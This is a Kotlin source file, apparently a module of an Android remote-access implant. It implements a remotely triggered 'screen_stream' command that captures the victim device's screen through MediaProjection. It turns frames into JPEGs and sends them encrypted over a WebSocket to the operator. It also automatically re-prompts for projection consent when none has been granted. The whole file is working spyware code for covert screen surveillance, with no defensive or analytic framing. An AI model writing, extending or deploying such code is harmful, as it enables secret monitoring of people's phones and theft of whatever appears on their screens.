package com.platform.agent.modules

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.util.DisplayMetrics
import com.platform.agent.core.Clock
import com.platform.agent.core.Logx
import com.platform.agent.net.WsClient
import com.platform.agent.service.ImplantService
import com.platform.agent.ui.ProjectionGrant
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong

object ScreenStreamModule : ImplantModule {
    override val commandName = "screen_stream"

    private val running = AtomicBoolean(false)
    private val lastFrameMs = AtomicLong(0L)
    private val holdsLock = AtomicBoolean(false)

    @Volatile private var workerThread: HandlerThread? = null
    @Volatile private var workerHandler: Handler? = null
    @Volatile private var mediaProjection: MediaProjection? = null
    @Volatile private var virtualDisplay: VirtualDisplay? = null
    @Volatile private var imageReader: ImageReader? = null
    @Volatile private var activeTokenId: Int = 0
    @Volatile private var projectionCallback: MediaProjection.Callback? = null

    @Volatile private var pendingResultCode: Int = Activity.RESULT_CANCELED
    @Volatile private var pendingData: Intent? = null

    fun setProjectionGrant(resultCode: Int, data: Intent?) {
        pendingResultCode = resultCode
        pendingData = data
    }
    fun setProjectionConsent(resultCode: Int, data: Intent?) { setProjectionGrant(resultCode, data) }

    /** Called by ScreenLock when screen_capture needs exclusive projection access. */
    fun forceStopForCapture() {
        if (!running.get() && !holdsLock.get()) return
        Logx.w("ScreenStreamModule", "forceStopForCapture")
        stopStreamInternal(waitTeardown = true)
    }

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val start = params.optBoolean("start", true)
        if (!start) {
            stopStreamInternal(waitTeardown = false)
            return JSONObject().put("ok", true).put("streaming", false)
        }
        if (running.get()) {
            return JSONObject().put("ok", true).put("streaming", true).put("status", "already_running")
        }

        val token = ProjectionGrant.current()
        val localData = pendingData
        val resultCode = if (token != null) token.resultCode else pendingResultCode
        val data = token?.data ?: localData
        if (resultCode != Activity.RESULT_OK || data == null) {
            running.set(false)
            val autoPrompt = params.optBoolean("auto_prompt_consent", true)
            if (autoPrompt) {
                ProjectionGrant.setPendingAction {
                    try { execute(context, params) }
                    catch (ex: Exception) { Logx.e("ScreenStreamModule", "pending auto-start failed", ex) }
                }
            }
            val prompted = if (autoPrompt) ProjectionGrant.requestConsentIfNeeded(context) else false
            return ProjectionGrant.missingConsentResult(prompted)
                .put("error", "needs_media_projection_consent")
        }

        if (!ScreenLock.acquireOrPreempt("stream", waitMs = 2500L, preemptStream = false)) {
            return JSONObject()
                .put("ok", false)
                .put("error", "screen_busy")
                .put("holder", ScreenLock.currentHolder() ?: "unknown")
                .put("hint", "Screen capture is in progress; retry shortly.")
        }
        holdsLock.set(true)
        if (!running.compareAndSet(false, true)) {
            holdsLock.set(false)
            ScreenLock.release("stream")
            return JSONObject().put("ok", true).put("streaming", true).put("status", "already_running")
        }

        val fgs = ImplantService.instance
        if (fgs == null) {
            running.set(false)
            holdsLock.set(false)
            ScreenLock.release("stream")
            return JSONObject().put("ok", false).put("error", "implant_service_unavailable")
        }

        val intervalMs = params.optLong("interval_ms", 400L).coerceIn(150L, 5000L)
        val scaleDiv = params.optInt("scale_divisor", 2).coerceIn(1, 4)
        val quality = params.optInt("quality", 65).coerceIn(20, 95)

        return try {
            fgs.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
            val mpm = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            val projection = mpm.getMediaProjection(resultCode, Intent(data)) ?: run {
                stopStreamInternal(waitTeardown = false)
                return JSONObject().put("ok", false).put("error", "media_projection_null")
            }

            val metrics: DisplayMetrics = context.resources.displayMetrics
            val width = (metrics.widthPixels / scaleDiv).coerceAtLeast(320)
            val height = (metrics.heightPixels / scaleDiv).coerceAtLeast(240)
            val density = metrics.densityDpi

            val thread = HandlerThread("ScreenStreamWorker").apply { start() }
            val handler = Handler(thread.looper)
            val reader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)

            reader.setOnImageAvailableListener({ ir ->
                val image = try { ir.acquireLatestImage() } catch (_: Exception) { null }
                if (image == null) return@setOnImageAvailableListener
                try {
                    if (!running.get()) return@setOnImageAvailableListener
                    val now = Clock.monotonicMillis()
                    val prev = lastFrameMs.get()
                    if (now - prev < intervalMs) return@setOnImageAvailableListener
                    if (!lastFrameMs.compareAndSet(prev, now)) return@setOnImageAvailableListener

                    val plane = image.planes[0]
                    val rowStride = plane.rowStride
                    val pixelStride = plane.pixelStride
                    val rowPadding = rowStride - pixelStride * width
                    val padded = Bitmap.createBitmap(
                        width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888
                    )
                    padded.copyPixelsFromBuffer(plane.buffer)
                    val cropped = Bitmap.createBitmap(padded, 0, 0, width, height)
                    if (cropped !== padded) padded.recycle()

                    val out = ByteArrayOutputStream()
                    cropped.compress(Bitmap.CompressFormat.JPEG, quality, out)
                    cropped.recycle()
                    WsClient.current()?.sendEncryptedEvent("screen_frame", out.toByteArray(), "image/jpeg")
                } catch (ex: Exception) {
                    Logx.d("ScreenStreamModule", "Frame error: ${ex.message}")
                } finally {
                    try { image.close() } catch (_: Exception) {}
                }
            }, handler)

            // NOTE: only treat onStop() as "stream was killed by the OS" —
            // do NOT invalidate the shared grant here, or a screen_capture
            // running concurrently loses its token. Just stop our stream.
            val cb = object : MediaProjection.Callback() {
                override fun onStop() {
                    Logx.w("ScreenStreamModule", "MediaProjection.onStop from system")
                    stopStreamInternal(waitTeardown = false)
                }
            }
            projection.registerCallback(cb, handler)
            projectionCallback = cb

            val display = projection.createVirtualDisplay(
                "PlatformScreenStream", width, height, density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.surface, null, handler
            )

            mediaProjection = projection
            imageReader = reader
            virtualDisplay = display
            workerThread = thread
            workerHandler = handler
            activeTokenId = token?.id ?: 0

            JSONObject()
                .put("ok", true)
                .put("streaming", true)
                .put("width", width)
                .put("height", height)
                .put("interval_ms", intervalMs)
        } catch (ex: Exception) {
            Logx.e("ScreenStreamModule", "Failed to start screen stream", ex)
            stopStreamInternal(waitTeardown = false)
            JSONObject().put("ok", false).put("error", ex.message ?: "screen_stream_failed")
        }
    }

    private fun stopStreamInternal(waitTeardown: Boolean) {
        running.set(false)
        val threadAtCall = workerThread
        val handlerAtCall = workerHandler
        val readerAtCall = imageReader
        val displayAtCall = virtualDisplay
        val projectionAtCall = mediaProjection
        val callbackAtCall = projectionCallback
        val usedTokenId = activeTokenId

        // Clear refs first so re-entry is a no-op.
        virtualDisplay = null
        imageReader = null
        mediaProjection = null
        workerThread = null
        workerHandler = null
        projectionCallback = null
        activeTokenId = 0

        val run = {
            try { displayAtCall?.release() } catch (_: Exception) {}
            try { readerAtCall?.close() } catch (_: Exception) {}
            try {
                if (callbackAtCall != null) projectionAtCall?.unregisterCallback(callbackAtCall)
            } catch (_: Exception) {}
            try { projectionAtCall?.stop() } catch (_: Exception) {}
            try { threadAtCall?.quitSafely() } catch (_: Exception) {}

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
            }

            // The stream consumed this token; invalidate it so a later
            // screen_capture will request a fresh consent dialog if needed.
            if (usedTokenId != 0) ProjectionGrant.invalidate(usedTokenId)

            if (holdsLock.compareAndSet(true, false)) ScreenLock.release("stream")
        }

        if (waitTeardown) run() else {
            // Best-effort async teardown on the worker handler if possible.
            val h = handlerAtCall
            if (h != null) h.post(run) else run()
        }

        pendingResultCode = Activity.RESULT_CANCELED
        pendingData = null
    }
}
